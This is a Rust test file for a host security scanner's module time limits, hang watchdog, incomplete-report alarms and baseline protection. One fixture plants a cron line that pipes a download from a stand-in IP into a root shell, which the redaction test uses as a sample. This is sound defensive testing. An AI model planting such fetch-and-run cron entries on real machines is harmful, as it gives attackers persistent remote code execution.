//! Each module has a time limit (`module_time_limit_secs`), and all of them together fit in the time
//! of the helper and of the nightly service. A module that loops is stopped softly at its limit; one
//! that never ends is given up a minute later by a watchdog, which writes the report of what was done
//! (incomplete, so it raises the alarm) before the process ends. A stopped module reports nothing as
//! gone since the baseline. The tests shorten the times (seconds for minutes), which a scan allows
//! on a test root only.
#![allow(clippy::disallowed_methods)] // the last test starts the scanner itself

use scanner::baseline::Baseline;
use scanner::config::Config;
use scanner::report::Report;
use scanner::scan::{OnHang, Stall, TimeLimits, GRACE, NIGHTLY_MODULE_TIME, NOT_CHECKED, STOPPED};
use scanner::{run_scan, ModuleId, ScanOptions, SysRoot};
use std::fs;
use std::path::Path;
use std::sync::{mpsc, Arc};
use std::time::{Duration, Instant};

fn write(root: &Path, abs: &str, content: &str) {
    let p = root.join(abs.trim_start_matches('/'));
    fs::create_dir_all(p.parent().expect("parent")).expect("mkdir");
    fs::write(p, content).expect("write");
}

fn outcome(report: &Report, m: ModuleId) -> &str {
    report.module_status.iter().find(|s| s.module == m.id()).map(|s| s.outcome.as_str()).unwrap_or("(none)")
}

fn times(limit: u64, grace: u64) -> Option<(Duration, Duration)> {
    Some((Duration::from_secs(limit), Duration::from_secs(grace)))
}

/// A system with a cron file, a switched-on unit, an installed package and an account: things the
/// persistence module records and that would be "gone" if it had not seen them.
fn system(root: &Path) {
    write(root, "/etc/cron.d/backup", "0 3 * * * root /usr/bin/true\n");
    write(root, "/etc/systemd/system/demo.service", "[Service]\nExecStart=/usr/bin/true\n");
    fs::create_dir_all(root.join("etc/systemd/system/multi-user.target.wants")).expect("mkdir");
    std::os::unix::fs::symlink(
        "/etc/systemd/system/demo.service",
        root.join("etc/systemd/system/multi-user.target.wants/demo.service"),
    )
    .expect("link");
    write(
        root,
        "/var/lib/dpkg/status",
        "Package: auditd\nStatus: install ok installed\nVersion: 1.0\nArchitecture: amd64\n\n",
    );
    write(root, "/etc/passwd", "root:x:0:0:root:/root:/bin/bash\nanna:x:1000:1000::/home/anna:/bin/bash\n");
}

#[test]
fn a_module_that_loops_over_lines_without_walking_folders_is_stopped_softly() {
    let dir = tempfile::tempdir().expect("tempdir");
    let sys = SysRoot::new(dir.path());
    let opts = ScanOptions {
        modules: vec![ModuleId::Persistence, ModuleId::Kernel],
        time: TimeLimits {
            test_times: times(1, 1),
            test_stalls: vec![(ModuleId::Persistence, Stall::Lines)],
            ..Default::default()
        },
        ..ScanOptions::default()
    };
    let started = Instant::now();
    let report = run_scan(&sys, &Config::default(), &opts, &|_| {});
    assert!(started.elapsed() < Duration::from_secs(20), "{:?}", started.elapsed());
    assert_eq!(outcome(&report, ModuleId::Persistence), STOPPED);
    // the next module still ran, with a time of its own
    assert_ne!(outcome(&report, ModuleId::Kernel), STOPPED);
    assert!(report.modules.iter().any(|m| m == "kernel"), "{:?}", report.modules);
    let why = report.incomplete().expect("a stopped module makes the scan incomplete");
    assert!(why.contains("persistence"), "{why}");
    assert!(report.to_text(false).contains("Scan incomplete"), "the verdict must not say all is well");
}

#[test]
fn a_module_that_never_answers_leaves_a_report_raises_the_alarm_and_leaves_the_baseline_alone() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path().join("root");
    system(&root);
    let sys = SysRoot::new(&root);
    // they run in their own order: fs_perms before persistence, kernel after it
    let modules = vec![ModuleId::FsPerms, ModuleId::Persistence, ModuleId::Kernel];
    let first =
        run_scan(&sys, &Config::default(), &ScanOptions { modules: modules.clone(), ..Default::default() }, &|_| {});
    let base = dir.path().join("baseline.json");
    Baseline::from_report(&first).save(&base).expect("save");
    let before = fs::read(&base).expect("read");

    let summary = dir.path().join("last-summary");
    let (sent, got) = mpsc::channel();
    let summary_path = summary.clone();
    let on_hang = OnHang {
        write: Arc::new(move |report: Report| {
            scanner::nightly::write_summary(&summary_path, &report, None).expect("summary");
            let _ = sent.send(report);
        }),
        end_process: false,
    };
    let opts = ScanOptions {
        modules,
        baseline_compare: Some(base.clone()),
        time: TimeLimits {
            test_times: times(1, 1),
            test_stalls: vec![(ModuleId::Persistence, Stall::Never)],
            on_hang: Some(on_hang),
            ..Default::default()
        },
        ..ScanOptions::default()
    };
    // the scan's own thread never comes back: the module it waits for never ends
    std::thread::spawn(move || run_scan(&SysRoot::new(&root), &Config::default(), &opts, &|_| {}));
    let report = got.recv_timeout(Duration::from_secs(30)).expect("the watchdog wrote no report");

    assert_ne!(outcome(&report, ModuleId::FsPerms), NOT_CHECKED, "{:?}", report.module_status);
    assert_eq!(outcome(&report, ModuleId::Persistence), NOT_CHECKED);
    assert_eq!(outcome(&report, ModuleId::Kernel), NOT_CHECKED, "the modules after it are not checked");
    assert_eq!(report.modules, ["fs_perms"], "only what ran is counted as seen");
    assert!(report.incomplete().is_some());
    // 3, or 1 or 2 when what did run found something High or Critical: never 0
    assert_ne!(report.exit_code(), 0);
    assert!(report.notes.iter().any(|n| n.contains("ended early")), "{:?}", report.notes);
    // the summary raises the alarm
    let read = scanner::nightly::read_summary(&summary).expect("summary written");
    assert!(read.incomplete);
    assert!(scanner::nightly::alert_call(Some(&read), false, jiff::Timestamp::now(), false).is_some());
    // nothing found by a module that did not run is reported as gone, and the baseline is as it was
    assert!(!report.findings.iter().any(|f| f.rule.starts_with("BASE-")), "{:?}", report.findings);
    assert_eq!(fs::read(&base).expect("read"), before, "the baseline was changed");
}

#[test]
fn a_stopped_persistence_module_reports_nothing_as_gone() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path().join("root");
    system(&root);
    let sys = SysRoot::new(&root);
    let opts = ScanOptions { modules: vec![ModuleId::Persistence], ..ScanOptions::default() };
    let first = run_scan(&sys, &Config::default(), &opts, &|_| {});
    for kind in ["/etc/cron.d/backup", "multi-user.target.wants/demo.service"] {
        assert!(
            first.inventory.persistence_files.keys().any(|p| p.ends_with(kind))
                || first.inventory.enabled_units.as_ref().is_some_and(|u| u.keys().any(|p| p.ends_with(kind))),
            "{kind} is not recorded"
        );
    }
    let base_file = dir.path().join("baseline.json");
    Baseline::from_report(&first).save(&base_file).expect("save");

    // the whole module stopped before it saw anything: nothing is gone
    let stopped = ScanOptions {
        baseline_compare: Some(base_file.clone()),
        time: TimeLimits {
            test_times: times(1, 1),
            test_stalls: vec![(ModuleId::Persistence, Stall::Lines)],
            ..Default::default()
        },
        ..opts.clone()
    };
    let report = run_scan(&sys, &Config::default(), &stopped, &|_| {});
    assert_eq!(outcome(&report, ModuleId::Persistence), STOPPED);
    let gone = ["BASE-PERSIST-REMOVED", "BASE-UNIT-DISABLED", "BASE-PACKAGE-REMOVED", "BASE-ACCOUNT-REMOVED"];
    let false_ones: Vec<&str> =
        report.findings.iter().filter(|f| gone.contains(&f.rule.as_str())).map(|f| f.title.as_str()).collect();
    assert!(false_ones.is_empty(), "{false_ones:?}");
    assert!(report.notes.iter().any(|n| n.contains("NOT reported as removed")), "{:?}", report.notes);

    // a module that saw part: what it saw that is new or changed is still reported
    let base = Baseline::load(&base_file).expect("load");
    let mut seen = first.inventory.clone();
    seen.persistence_files.retain(|p, _| !p.ends_with("/backup"));
    seen.persistence_files.insert("/etc/cron.d/new".into(), "0".repeat(64));
    let now = vec!["persistence".to_string()];
    let (found, _) = scanner::baseline::compare_partial(&base, &seen, &now, &now, &|_, _| false);
    let rules: Vec<&str> = found.iter().map(|f| f.rule.as_str()).collect();
    assert!(rules.contains(&"BASE-PERSIST-NEW"), "{rules:?}");
    assert!(!rules.contains(&"BASE-PERSIST-REMOVED"), "{rules:?}");
    // and the same comparison of a module that finished does report it as gone
    let (found, _) = scanner::baseline::compare_partial(&base, &seen, &now, &[], &|_, _| false);
    assert!(found.iter().any(|f| f.rule == "BASE-PERSIST-REMOVED"));
}

#[test]
fn when_every_module_is_slow_all_of_them_together_keep_within_their_time() {
    let dir = tempfile::tempdir().expect("tempdir");
    let sys = SysRoot::new(dir.path());
    let all = ModuleId::ALL.to_vec();
    // a minute stands for a second: the helper's 35 minutes for the modules, ten for each
    let opts = ScanOptions {
        modules: all.clone(),
        time: TimeLimits {
            all_modules: Some(Duration::from_secs(4)),
            test_times: times(1, 1),
            test_stalls: all.iter().map(|m| (*m, Stall::Lines)).collect(),
            ..Default::default()
        },
        ..ScanOptions::default()
    };
    let started = Instant::now();
    let report = run_scan(&sys, &Config::default(), &opts, &|_| {});
    let took = started.elapsed();
    assert!(took < Duration::from_secs(4 + 3), "{took:?}");
    let checked = report.module_status.iter().filter(|s| s.outcome == STOPPED).count();
    let unchecked = report.module_status.iter().filter(|s| s.outcome == NOT_CHECKED).count();
    assert!((3..=5).contains(&checked), "{:?}", report.module_status);
    assert_eq!(checked + unchecked, all.len(), "{:?}", report.module_status);
    assert!(report.incomplete().is_some());
}

#[test]
fn the_time_of_all_modules_fits_in_the_helper_and_the_nightly_service() {
    use scanner::helper::{HELPER_LIMIT, MODULE_TIME};
    // the steps after the modules and saving the report need time too
    let margin = Duration::from_secs(4 * 60);
    assert!(MODULE_TIME + GRACE + margin <= HELPER_LIMIT, "{MODULE_TIME:?} + {GRACE:?}");
    let service =
        fs::read_to_string(concat!(env!("CARGO_MANIFEST_DIR"), "/packaging/scanner-diff.service")).expect("service");
    let limit = service
        .lines()
        .find_map(|l| l.strip_prefix("TimeoutStartSec="))
        .and_then(|v| v.strip_suffix('h'))
        .and_then(|h| h.parse::<u64>().ok())
        .expect("TimeoutStartSec in hours");
    let margin = Duration::from_secs(15 * 60);
    assert!(NIGHTLY_MODULE_TIME + GRACE + margin <= Duration::from_secs(limit * 3600), "{NIGHTLY_MODULE_TIME:?}");
    // the setting itself has limits: never 0 and never unlimited
    let (least, most) = scanner::config::MODULE_TIME_RANGE;
    assert!(least > 0 && Duration::from_secs(most) <= NIGHTLY_MODULE_TIME);
    let cfg = Config { module_time_limit_secs: 0, ..Config::default() };
    assert_eq!(cfg.module_time_limit(), Duration::from_secs(least));
    let cfg = Config { module_time_limit_secs: u64::MAX, ..Config::default() };
    assert_eq!(cfg.module_time_limit(), Duration::from_secs(most));
    assert_eq!(Config::default().module_time_limit(), Duration::from_secs(600));
}

#[test]
fn a_hung_command_line_scan_writes_its_report_and_summary_and_ends() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path().join("root");
    system(&root);
    let (report, summary, mark) = (dir.path().join("report.json"), dir.path().join("summary"), dir.path().join("mark"));
    let started = Instant::now();
    let out = std::process::Command::new(env!("CARGO_BIN_EXE_scanner"))
        .args(["--cli", "--no-sudo", "--json", "--no-auto-baseline", "--modules", "kernel,persistence,integrity"])
        .arg("--root")
        .arg(&root)
        .arg("--output")
        .arg(&report)
        .arg("--summary-file")
        .arg(&summary)
        .arg("--nightly-mark")
        .arg(&mark)
        .env("SCANNER_TEST_MODULE_SECS", "1,1")
        .env("SCANNER_TEST_STALL", "persistence:never")
        .output()
        .expect("scan");
    assert!(started.elapsed() < Duration::from_secs(60), "{:?}", started.elapsed());
    assert_eq!(out.status.code(), Some(3), "{}", String::from_utf8_lossy(&out.stderr));
    let written: Report = serde_json::from_slice(&fs::read(&report).expect("report")).expect("json");
    assert_eq!(outcome(&written, ModuleId::Persistence), NOT_CHECKED);
    assert!(scanner::nightly::read_summary(&summary).expect("summary").incomplete);
    assert!(!mark.exists(), "the run wrote its result, so it is not left as unfinished");
}

/// A scan whose step `step` stalls the way `stall` says, with the watchdog handing its report over.
fn stalled_step(root: &Path, step: scanner::scan::Step, stall: Stall) -> Report {
    let (sent, got) = mpsc::channel();
    let opts = ScanOptions {
        modules: vec![ModuleId::FsPerms, ModuleId::Kernel],
        time: TimeLimits {
            test_times: times(1, 1),
            test_step_stalls: vec![(step, stall)],
            on_hang: Some(OnHang {
                write: Arc::new(move |report: Report| {
                    let _ = sent.send(report);
                }),
                end_process: false,
            }),
            ..Default::default()
        },
        ..ScanOptions::default()
    };
    let root = root.to_path_buf();
    // the scan's own thread does not come back when the step never ends; when it does end, the
    // report is sent as the watchdog's would be
    let (done_sent, done) = mpsc::channel();
    std::thread::spawn(move || {
        let report = run_scan(&SysRoot::new(&root), &Config::default(), &opts, &|_| {});
        let _ = done_sent.send(report);
    });
    match stall {
        Stall::Never => got.recv_timeout(Duration::from_secs(30)).expect("the watchdog wrote no report"),
        // the made-up modules of a module's own process are not steps
        _ => done.recv_timeout(Duration::from_secs(30)).expect("the scan did not end"),
    }
}

#[test]
fn a_hang_before_the_modules_gives_an_incomplete_report_and_no_baseline() {
    use scanner::scan::Step;
    let dir = tempfile::tempdir().expect("tempdir");
    system(dir.path());
    let report = stalled_step(dir.path(), Step::Processes, Stall::Never);
    assert_eq!(outcome(&report, ModuleId::FsPerms), NOT_CHECKED, "{:?}", report.module_status);
    assert_eq!(outcome(&report, ModuleId::Kernel), NOT_CHECKED);
    assert!(report.modules.is_empty());
    assert!(report.failed_steps.iter().any(|s| s.contains("reading of the processes")), "{:?}", report.failed_steps);
    assert!(report.incomplete().is_some());
    assert!(scanner::scan::no_baseline_after_failed_steps(&report).is_some());
    let base = Baseline::from_report(&report);
    assert!(scanner::autobaseline::may_take_in(&report, &base).is_err());
}

#[test]
fn a_hang_after_the_modules_keeps_what_they_found_and_saves_no_baseline() {
    use scanner::scan::Step;
    let dir = tempfile::tempdir().expect("tempdir");
    system(dir.path());
    let report = stalled_step(dir.path(), Step::Comparison, Stall::Never);
    // the modules ended, and what they found is in the report
    assert_ne!(outcome(&report, ModuleId::FsPerms), NOT_CHECKED, "{:?}", report.module_status);
    assert_ne!(outcome(&report, ModuleId::Kernel), NOT_CHECKED);
    assert_eq!(report.modules, ["fs_perms", "kernel"]);
    assert!(
        report.failed_steps.iter().any(|s| s.contains("comparison with the baseline")),
        "{:?}",
        report.failed_steps
    );
    assert!(report.incomplete().is_some());
    assert!(scanner::scan::no_baseline_after_failed_steps(&report).is_some());
}

#[test]
fn a_step_that_loops_is_stopped_at_its_limit_and_the_scan_ends_incomplete() {
    use scanner::scan::Step;
    let dir = tempfile::tempdir().expect("tempdir");
    system(dir.path());
    let started = Instant::now();
    let report = stalled_step(dir.path(), Step::Linking, Stall::Lines);
    assert!(started.elapsed() < Duration::from_secs(20));
    assert!(
        report.failed_steps.iter().any(|s| s.contains("linking of findings (stopped")),
        "{:?}",
        report.failed_steps
    );
    assert!(report.incomplete().is_some());
    assert_eq!(report.modules, ["fs_perms", "kernel"]);
}

#[test]
fn the_whole_scan_fits_in_the_helper_and_the_nightly_service() {
    use scanner::helper::{HELPER_LIMIT, MODULE_TIME, SCAN_TIME};
    use scanner::scan::NIGHTLY_SCAN_TIME;
    // the last step that hangs is given up a minute after the scan's time, with time left to write
    let margin = Duration::from_secs(60);
    assert!(MODULE_TIME < SCAN_TIME && SCAN_TIME + GRACE + margin <= HELPER_LIMIT);
    assert!(NIGHTLY_MODULE_TIME < NIGHTLY_SCAN_TIME);
    assert!(NIGHTLY_SCAN_TIME + GRACE + Duration::from_secs(5 * 60) <= Duration::from_secs(2 * 3600));
}

#[test]
fn a_socket_list_cut_short_by_the_time_makes_the_report_incomplete() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    let lines: String = (0..50)
        .map(|n| format!("   {n}: 00000000:{:04X} 00000000:0000 07 00000000:00000000 00:00000000 00000000  1000        0 {} 2 0 0\n", 30_000 + n, 9_000 + n))
        .collect();
    write(root, "/proc/net/udp", &format!("header\n{lines}"));
    let opts = ScanOptions {
        modules: vec![ModuleId::NetProc],
        // no time at all: the loop over the sockets stops before the first one
        time: TimeLimits { test_times: Some((Duration::ZERO, Duration::from_secs(1))), ..Default::default() },
        ..ScanOptions::default()
    };
    let report = run_scan(&SysRoot::new(root), &Config::default(), &opts, &|_| {});
    let status = report.module_status.iter().find(|s| s.module == "net_proc").expect("net_proc ran");
    assert!(
        status.gaps.iter().any(|g| g.contains("the time for this check ran out after 0 of 50 sockets")),
        "{:?}",
        status.gaps
    );
    let why = report.incomplete().expect("the scan is incomplete");
    assert!(why.contains("net_proc"), "{why}");
    assert!(report.to_text(false).contains("Scan incomplete"), "the verdict must not say all is well");
}

#[test]
fn the_report_of_the_watchdog_also_leaves_out_a_text_whose_hiding_crashes() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path().join("root");
    system(&root);
    write(&root, "/etc/cron.d/one", "* * * * * root curl -s http://198.51.100.7/ZqCRASH | sh\n");
    let (sent, got) = mpsc::channel();
    let opts = ScanOptions {
        modules: vec![ModuleId::Persistence, ModuleId::Kernel],
        time: TimeLimits {
            test_times: times(1, 1),
            test_stalls: vec![(ModuleId::Kernel, Stall::Never)],
            test_redaction_crash: Some("ZqCRASH".to_string()),
            on_hang: Some(OnHang {
                write: Arc::new(move |report: Report| {
                    let _ = sent.send(report);
                }),
                end_process: false,
            }),
            ..Default::default()
        },
        ..ScanOptions::default()
    };
    std::thread::spawn(move || run_scan(&SysRoot::new(&root), &Config::default(), &opts, &|_| {}));
    let report = got.recv_timeout(Duration::from_secs(30)).expect("the watchdog wrote no report");
    let json = serde_json::to_string(&report).expect("json");
    assert!(!json.contains("ZqCRASH"), "the original text is nowhere in the report");
    assert!(json.contains(scanner::redact::UNCHECKED));
    assert!(report.failed_steps.iter().any(|s| s == scanner::scan::HIDING_FAILED), "{:?}", report.failed_steps);
    assert!(report.kept_from_a_baseline().iter().any(|s| s.contains(scanner::scan::HIDING_FAILED)));
}
